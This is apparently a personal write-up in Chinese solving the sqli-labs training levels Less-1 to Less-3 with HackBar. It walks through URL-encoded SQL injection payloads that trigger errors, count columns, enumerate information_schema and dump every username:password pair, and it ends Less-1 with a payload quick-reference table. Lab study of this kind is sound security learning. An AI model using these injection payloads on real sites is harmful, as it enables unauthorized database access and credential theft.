# sql-labs Less-1

- 日期：2026-11-19

| 字符 | 编码 | 说明 |
|---|---|---|
| `'` | `%27` | 单引号，用来闭合 SQL 字符串 |
| 空格 | `%20` | 避免 HackBar 把 `+` 转成 `%2B` |
| `-- ` | `--%20` | MySQL 行注释，`--` 后必须有空白 |

不要用 `+` 表示空格，也不要用 `#` 当注释。原因见第 6 节。

## 1. 准备环境

### 1.1 安装 HackBar

Firefox：

1. 地址栏输入 `about:addons`，回车。
2. 左侧点“扩展”。
3. 搜索 `HackBar`。
4. 选择评分较高、最近仍在维护的版本（常见的是 HackBar V2 或 HackBar Quantum），点“添加到 Firefox”。
5. 安装完成后，在工具栏右键，把 HackBar 图标固定出来。

Chrome / Edge：

1. 打开扩展商店，搜索 `HackBar V2`。
2. 如果商店里找不到（HackBar 曾多次下架），改用 Firefox，或者直接用浏览器地址栏执行本文的 URL，效果相同。

### 1.2 确认靶场可达

浏览器直接访问：

```
http://sql-lab/Less-1/?id=1
```

能看到 `Your Login name:Dumb` 和 `Your Password:Dumb` 就说明环境正常。

如果打不开，先确认 `sql-lab` 能解析、容器在运行，再继续。本文不涉及任何绕过网络限制的操作。

### 1.3 HackBar 界面速览

点击工具栏的 HackBar 图标，会弹出一个面板。不同版本布局略有差异，但核心只有两个：

- 顶部的 URL 输入框（有的版本叫 `Load URL`）：放完整 URL。
- `Execute`（或 `Send`）按钮：发送请求。

有的版本还有 `Split URL`、`Post data`、`URL Encode` 等按钮。本题是 GET，只需要 URL 输入框和 Execute。

如果面板上有自动编码开关，先关掉，再粘贴本文已经编码好的 URL，避免二次编码。

## 2. 十步通关

每一步都从 HackBar 的 URL 输入框开始：清空旧内容，粘贴新 URL，点 Execute。响应会显示在浏览器里（版本不同，可能刷新当前页或新开标签页）。

### 第 1 步：建立正常基线

粘贴：

```
http://sql-lab/Less-1/?id=1
```

点 Execute。

预期页面：

```
Your Login name:Dumb
Your Password:Dumb
```

为什么：先确认参数名是 `id`、正常回显长什么样。后面的报错和 UNION 结果都要和这个基线对比。

### 第 2 步：用单引号触发报错

粘贴：

```
http://sql-lab/Less-1/?id=1%27
```

点 Execute。

预期页面出现：

```
You have an error in your SQL syntax; check the manual that corresponds to your MySQL server version
for the right syntax to use near ''1'' LIMIT 0,1' at line 1
```

为什么：`%27` 解码后是 `'`。后端拼出的语句从 `id='1'` 变成 `id='1''`，第二个引号开启了一个未闭合的字符串，语句语法被破坏。

这条报错同时暴露了三件事：

- `id` 被单引号包裹；
- 尾部有 `LIMIT 0,1`；
- 错误信息会回显到页面。

关于 `''1''`：MySQL 的 `near` 片段是从最后一个字符串 token 的起始引号开始截取的，所以会把 `'1'` 一起带上。它不代表你输入了两对引号，实际输入就是 `1'`。

### 第 3 步：注释掉尾部，恢复合法语句

粘贴：

```
http://sql-lab/Less-1/?id=1%27--%20
```

点 Execute。

预期页面恢复：

```
Your Login name:Dumb
Your Password:Dumb
```

为什么：`--%20` 解码后是 `-- `。MySQL 的 `--` 注释要求后面跟空白，`%20` 正好提供这个空格。注释把残留的 `' LIMIT 0,1` 全部吃掉，语句变成合法的 `WHERE id='1'`。

如果这一步仍然报错，先检查 URL 末尾是不是 `--%20`，以及 `--` 和 `%20` 之间有没有被插件插入别的内容。

### 第 4 步：判断列数（3 列）

先粘贴：

```
http://sql-lab/Less-1/?id=1%27%20order%20by%203--%20
```

点 Execute，页面应正常显示 Dumb。

再粘贴：

```
http://sql-lab/Less-1/?id=1%27%20order%20by%204--%20
```

点 Execute，页面不再显示登录行，而是报错：

```
Unknown column '4' in 'order clause'
```

为什么：`ORDER BY 3` 按 select 列表的第 3 列排序，合法；`ORDER BY 4` 超出列数，MySQL 直接报 `Unknown column`。3 正常、4 报错，说明 `SELECT *` 是 3 列。

注意：这一步的状态码仍然是 200，报错是 PHP 把 `mysql_error()` 拼进 HTML 的结果。判断依据是页面内容，不是状态码。

### 第 5 步：找回显位

粘贴：

```
http://sql-lab/Less-1/?id=-1%27%20union%20select%201,2,3--%20
```

点 Execute。

预期页面：

```
Your Login name:2
Your Password:3
```

为什么：

- `id=-1` 查不到记录，原查询结果为空；
- `UNION SELECT 1,2,3` 造出一行；
- `LIMIT 0,1` 取合并结果的第一行，也就是我们造的这一行；
- 页面打印第 2 列和第 3 列，所以看到 `2` 和 `3`。

如果页面还是 Dumb，说明 `id` 没有变成 `-1`，或者注释没生效，原查询的记录仍然排在前面。

### 第 6 步：读库名和版本

粘贴：

```
http://sql-lab/Less-1/?id=-1%27%20union%20select%201,database(),version()--%20
```

点 Execute。

预期页面：

```
Your Login name:security
Your Password:5.7.26
```

为什么：`database()` 返回当前库名，`version()` 返回数据库版本。放在第 2、3 列，正好对应页面的两个回显位置。

### 第 7 步：列出当前库的表

粘贴：

```
http://sql-lab/Less-1/?id=-1%27%20union%20select%201,2,group_concat(table_name)%20from%20information_schema.tables%20where%20table_schema=database()--%20
```

点 Execute。

预期页面：

```
Your Login name:2
Your Password:emails,referers,uagents,users
```

为什么：`information_schema.tables` 是 MySQL 自带的元数据表，`table_schema=database()` 把范围限定在当前库 `security`。`group_concat` 把多行表名拼成一个字符串，因为页面一次只显示一行。

``` sql
还原

URL 解码后：

-1' union select 1,2,group_concat(table_name) from information_schema.tables where table_schema=database()-- 

后端拼进模板：

SELECT * FROM users WHERE id='-1' union select 1,2,group_concat(table_name)
from information_schema.tables where table_schema=database()-- ' LIMIT 0,1

--  是行注释，把它后面的 ' LIMIT 0,1 全部吃掉。真正执行的语句是：

SELECT * FROM users WHERE id='-1'
UNION
SELECT 1, 2, group_concat(table_name)
FROM information_schema.tables
WHERE table_schema = database()
```

逐段拆解

| 片段 | 作用 |
|---|---|
| id=-1 | 让第一条查询查不到记录，结果集为空 |
| ' | 闭合 id='...' 里的字符串，让后面的内容变成 SQL 语法 |
| union | 把第二条 SELECT 的结果拼到第一条后面 |
| select 1,2,... | 凑够 3 列，1 和 2 是占位常量 |
| group_concat(table_name) | 把所有表名聚合成一个字符串，放在第 3 列 |
| from information_schema.tables | 从 MySQL 自带的元数据表里查表信息 |
| where table_schema=database() | 只查当前库（也就是 security）的表 |
| --%20 | 注释掉尾部残留的 ' LIMIT 0,1 |

``` sql
为什么结果出现在 Password 那一行

UNION 的列名沿用第一条 SELECT。第一条是 SELECT * FROM users，列名依次是 id, username, password。所以合并后的三列是：

第 1 列 id       = 1
第 2 列 username = 2
第 3 列 password = emails,referers,uagents,users

页面只打印 $row['username'] 和 $row['password']，也就是第 2、3 列，于是显示成：

Your Login name:2
Your Password:emails,referers,uagents,users

数字 2 是故意放的“占位标记”，用来证明第 2 列确实会回显；真正要的数据在第 3 列。

三个“必须”

1. 必须正好 3 列。第一条 SELECT * 是 3 列，UNION 两侧列数不一致会报 The used SELECT statements have a different number of columns。
2. 必须让第一条查询为空。LIMIT 0,1 作用在 UNION 合并后的结果上，只取第一行。如果 id=1 有记录，第一条的结果排在最前面，我们伪造的行会被丢掉，页面还是 Dumb。-1 查不到记录，伪造行就成了第一行。
3. 必须用 group_concat。页面只 mysql_fetch_array 一次，只显示一行。information_schema.tables 里 security 库有 4 张表，不用聚合会返回 4 行，后面的行根本显示不出来；聚合后 4 个表名变成一行字符串，一次就能看全。

information_schema 是什么

它是 MySQL 5.0 以后自带的虚拟元数据库，不存业务数据，只存“数据库自己的信息”。information_schema.tables 每行对应一张表或视图，常用字段有：

- TABLE_SCHEMA：表属于哪个库
- TABLE_NAME：表名
- TABLE_TYPE：基表还是视图
- ENGINE：存储引擎
- TABLE_ROWS：大致行数

database() 返回当前连接默认库的名字，这里是 security，所以 table_schema=database() 等价于 table_schema='security'。结果是 emails,referers,uagents,users 四张表。

为什么用 %27 和 %20

浏览器把 URL 交给服务器前会做一次解码，PHP 的 $_GET 再解码一次。%27 解出来是 '，%20 解出来是空格。-- 注释要求后面必须有空白，所以末尾必须有一个空格；直接写 -- 不带空格，MySQL 不认，整条语句继续解析后面的 ' LIMIT 0,1，立刻报错。

用 %20 而不是 +，是为了避免某些客户端把 + 当成字面加号编码成 %2B；%20 在任何客户端里都稳定表示空格。

执行顺序

MySQL 先算 FROM 和 WHERE，再算 SELECT 的表达式，然后做 UNION 合并，最后才应用 LIMIT。所以 LIMIT 0,1 限制的是合并后的整体，不是单独限制第二条 SELECT。

可以怎么变

- 换库：where table_schema=0x7365637572697479（security 的十六进制），或者直接写 'security'。
- 过滤视图：加 and table_type='BASE TABLE'，只留基表。
- 换分隔符：group_concat(table_name separator 0x0a)，用换行分隔，读起来更清楚。
- 表名太长被截断：group_concat 默认上限由 group_concat_max_len 控制（常见默认 1024 字节），超长会截断；可以改用 substring_index 分段取。
- 想按名字排序：group_concat(table_name order by table_name)。

一句话总结：这条 payload 先让原查询查空，再用 UNION 伪造一行三列的结果，把 information_schema.tables 里当前库的表名聚合成一个字符串塞进第 3 列，最后用注释去掉 LIMIT，让页面把这一行当成正常用户信息打印出来。
```


### 第 8 步：列出 users 表的字段

粘贴：

```
http://sql-lab/Less-1/?id=-1%27%20union%20select%201,2,group_concat(column_name)%20from%20information_schema.columns%20where%20table_schema=database()%20and%20table_name=0x7573657273--%20
```

点 Execute。

预期页面：

```
Your Login name:2
Your Password:id,username,password
```

为什么：`0x7573657273` 是字符串 `users` 的十六进制写法，等价于 `table_name='users'`，这样 URL 里不用再嵌单引号，少一层编码麻烦。

### 第 9 步：一次拖出全部账号密码

粘贴：

```
http://sql-lab/Less-1/?id=-1%27%20union%20select%201,group_concat(username,0x3a,password),3%20from%20users--%20
```

点 Execute。

预期页面：

```
Your Login name:Dumb:Dumb,Angelina:I-kill-you,Dummy:p@ssword,secure:crappy,stupid:stupidity,
superman:genious,batman:mob!le,admin:admin,admin1:admin1,admin2:admin2,admin3:admin3,
dhakkan:dumbo,admin4:admin4
Your Password:3
```

为什么：`group_concat(username,0x3a,password)` 把同一行的用户名和密码用冒号拼在一起，行与行之间默认用逗号分隔，一次查询就能把整张表塞进一个单元格。`0x3a` 是冒号。

至此 Less-1 完成。要拿的目标账号是 `admin:admin`。

### 第 10 步（可选）：flag 不在 users 表时

如果靶场把 flag 放在别的库，先枚举所有库：

```
http://sql-lab/Less-1/?id=-1%27%20union%20select%201,2,group_concat(schema_name)%20from%20information_schema.schemata--%20
```

拿到库名后，把第 7、8、9 步里的 `database()` 换成具体库名，重复“表 → 列 → 数据”的流程。

## 3. 在 HackBar 里抓证据

HackBar 只显示页面内容，看不到状态行和响应头。写 WP 需要这些字段时，用浏览器开发者工具：

1. 按 F12 打开开发者工具。
2. 切到 Network（网络）面板。
3. 勾选 Preserve log（保留日志）。
4. 在 HackBar 里点一次 Execute。
5. 在 Network 列表里点最新那条请求。
6. 看 Headers → Response Headers，记录 `Content-Length`。
7. 看 Response 标签，复制响应正文。
8. 右键请求 → Copy → Copy as cURL，可以得到这次请求的完整原文。

本文实际跑出来的长度：

| 步骤 | 长度 | 关键回显 |
|---|---|---|
| 正常页 `id=1` | 721 | Dumb / Dumb |
| 单引号报错 | 830 | `near ''1'' LIMIT 0,1'` |
| 注释恢复 | 721 | Dumb / Dumb |
| `order by 3` | 721 | Dumb / Dumb |
| `order by 4` | 706 | 无登录行，报错 |
| `union 1,2,3` | 715 | 2 / 3 |
| `database(),version()` | 727 | security / 5.7.26 |
| 列表 | 743 | emails,referers,uagents,users |
| 列字段 | 734 | id,username,password |
| 拖数据 | 902 | 14 组账号密码 |

## 4. 原理

后端等价代码：

```php
$id = $_GET['id'];
$sql = "SELECT * FROM users WHERE id='$id' LIMIT 0,1";
$result = mysql_query($sql);
```

SQL 引擎先做词法分析和语法分析，再执行。正常输入 `1` 时，它位于两个引号之间，只是字符串内容；输入 `1'` 时，引号提前结束了字符串字面量，后面的字符进入语法解析，语法树被改写，于是报错。

注入的本质是数据和代码没有分离。用户输入参与了 SQL 语法解析，而不是仅仅作为一个值被比较。

后续利用依赖的规则：

- `-- ` 是行注释，`--` 后必须有空白；`%20` 提供这个空格。
- `ORDER BY n` 按 select 列表的位置引用列，越界报 `Unknown column`，可用于数列。
- `UNION` 要求两侧列数相同、类型兼容，结果按列合并；列名继承第一条 SELECT。
- `LIMIT 0,1` 作用在合并后的结果集上，只取第一行，所以第一条查询必须查空。
- `information_schema` 是 MySQL 5.0 以后自带的元数据库，表名、列名都以普通表存储。
- 页面只打印第 2、3 列，所以数据必须放在这两个位置。
- 页面回显 `mysql_error()`，所以语法错误、列数错误都能直接看到；没有错误回显时只能改用布尔盲注或时间盲注。

## 5. 常见问题排查

| 现象 | 原因 | 处理 |
|---|---|---|
| 页面没变化，仍是 Dumb | `%27` 没发出去，或浏览器缓存 | 看 URL 里是否有 `%27`；按 Ctrl+F5 强制刷新 |
| 报错里出现 `%2527` | URL 被二次编码 | 关掉 HackBar 的自动编码，再粘贴本文 URL |
| `--` 后面的空格丢了 | `+` 被编码成 `%2B` | 统一用 `--%20` |
| 请求变成 400 | URL 里出现了未编码的空格 | 空格全部写成 `%20` |
| 注释后面内容没消失 | 用了 `#`，被浏览器当片段截断 | 改用 `--%20` |
| `order by 4` 没有报错 | 列数不是 3，或 payload 被改动 | 从 1 开始逐步加，观察第一次报错的位置 |
| UNION 报列数不一致 | 两侧列数不同 | 回到第 4 步重新确认列数 |
| UNION 行不显示 | 忘了 `id=-1`，或注释没生效 | 确认第一条查询查空、`--%20` 完整 |
| `Unknown column '4'` | 正常现象 | 说明列数是 3，继续下一步 |


## 附录：全部 payload 速查

| 目的 | URL |
|---|---|
| 基线 | `http://sql-lab/Less-1/?id=1` |
| 单引号报错 | `http://sql-lab/Less-1/?id=1%27` |
| 注释闭合 | `http://sql-lab/Less-1/?id=1%27--%20` |
| 列数 3 | `http://sql-lab/Less-1/?id=1%27%20order%20by%203--%20` |
| 列数 4（报错） | `http://sql-lab/Less-1/?id=1%27%20order%20by%204--%20` |
| 回显位 | `http://sql-lab/Less-1/?id=-1%27%20union%20select%201,2,3--%20` |
| 库名/版本 | `http://sql-lab/Less-1/?id=-1%27%20union%20select%201,database(),version()--%20` |
| 表名 | `http://sql-lab/Less-1/?id=-1%27%20union%20select%201,2,group_concat(table_name)%20from%20information_schema.tables%20where%20table_schema=database()--%20` |
| 列名 | `http://sql-lab/Less-1/?id=-1%27%20union%20select%201,2,group_concat(column_name)%20from%20information_schema.columns%20where%20table_schema=database()%20and%20table_name=0x7573657273--%20` |
| 拖数据 | `http://sql-lab/Less-1/?id=-1%27%20union%20select%201,group_concat(username,0x3a,password),3%20from%20users--%20` |
| 枚举所有库 | `http://sql-lab/Less-1/?id=-1%27%20union%20select%201,2,group_concat(schema_name)%20from%20information_schema.schemata--%20` |

![alt text](sqli-less1-call-chain.png)


# sql-labs Less-2
- 2026-12-1
## ?id=1'
首先尝试了这个 返回 `'' LIMIT 0,1' at line 1` 注意最前面的两个 **''** 说明这道题相较于上一道题目只是 `$id` 外面添加了一层'' 所以才出现了上述的结果
综上 我们不用在考虑加上`%27`也就是'了
想要得到密码就是 把上一道题最后一个payload将%27删掉就可以了

![alt text](image.png)

# sql-labs Less-3
- 2026-12-2
## 先尝试了一下 http://sql-lab/Less-3/?id=1--%20
页面回显
Welcome    Dhakkan
Your Login name:Dumb
Your Password:Dumb
说明：-- 还在字符串里面，并没有开始注释
于是猜测这一行的代码应该是 `SELECT * FROM users WHERE id=('$id') LIMIT 0,1`
输入 `id=1--%20 `
带入sql后成为 `SELECT * FROM users WHERE id=('1-- ') LIMIT 0,1`
MySQL 看到的是：`WHERE id = '1-- '`
而 id 是整数列。MySQL 在做比较时会把字符串转换成数字，读取前面的数字部分：`1-- `  →  1 最终查到了 id=1 的 Dumb 用户
## 接着尝试了 `http://sql-lab/Less-3/?id=-1%27%29%20UNION%20SELECT%201,2,3--%20`
现在页面显示：

Your Login name: 2
Your Password: 3

说明 UNION SELECT 1,2,3 成功了：第 2 列会显示成用户名，第 3 列会显示成密码位置。数字 2、3 只是占位标记，接下来把它们替换成真正的查询函数

先确认当前连接实际使用的是 security 库，并确认数据库版本；这能验证 database() 和 version() 能正常回显，再继续枚举表名。

## /Less-3/?id=-1%27%29%20UNION%20SELECT%201,database(),version()--%20
`-1') UNION SELECT 1,database(),version()--`
回显
Welcome    Dhakkan
Your Login name:security
Your Password:5.7.26
security 是当前数据库名

## 读取表名 /Less-3/?id=-1%27%29%20UNION%20SELECT%201,group_concat(table_name),3%20FROM%20information_schema.tables%20WHERE%20table_schema=database()--%20
解码之后得到
``` sql
-1') UNION SELECT 1,group_concat(table_name),3
FROM information_schema.tables
WHERE table_schema=database()-- 
```
回显
Welcome    Dhakkan
Your Login name:emails,referers,uagents,users
Your Password:3

重点是找到 `users` 表

在MySQL数据库管理系统中，`TABLE_SCHEMA`代表了数据库的逻辑结构和组织方式。`TABLE_SCHEMA`通常指的是数据库的名称，是`MySQL`中用于组织和管理表、视图、存储过程等数据库对象的顶层结构 database()是一个SQL函数，用于返回当前使用的数据库的名称

![alt text](image-1.png)

## 再读取 users 的字段名 /Less-3/?id=-1%27%29%20UNION%20SELECT%201,group_concat(column_name),3%20FROM%20information_schema.columns%20WHERE%20table_schema=database()%20AND%20table_name=%27users%27--%20
解码后：

-1') UNION SELECT 1,group_concat(column_name),3
FROM information_schema.columns
WHERE table_schema=database()
  AND table_name='users'--

用图书馆/物业档案做比喻

把 MySQL 想成一栋大楼：

| 比喻 | SQL 里的东西 |
|---|---|
| 大楼的物业档案室 | information_schema |
| 档案室里的一本“房间物品登记册” | columns |
| 这张登记卡属于哪一栋楼/哪个数据库 | TABLE_SCHEMA |
| 属于哪个房间/哪张表 | TABLE_NAME |
| 房间里有什么物品/哪个字段 | COLUMN_NAME |
| “我现在所在的这栋楼” | database() |

所以这段 SQL 的意思是：

> 打开物业档案室里的“字段登记册”，只找当前这栋楼里、名叫 users 的那个房间，把这个房间里所有物品的名字列出来。

回显

Welcome    Dhakkan
Your Login name:id,username,password
Your Password:3

## 最后读取账号密码 /Less-3/?id=-1%27%29%20UNION%20SELECT%201,group_concat(concat(username,0x3a,password)),3%20FROM%20users--%20

解码后：

-1') UNION SELECT 1,group_concat(concat(username,0x3a,password)),3
FROM users-- 

0x3a 是冒号，concat() 把用户名和密码拼成：
username:password
group_concat() 再把多行合并成一行，因为页面只显示一行。

![alt text](image-3.png)



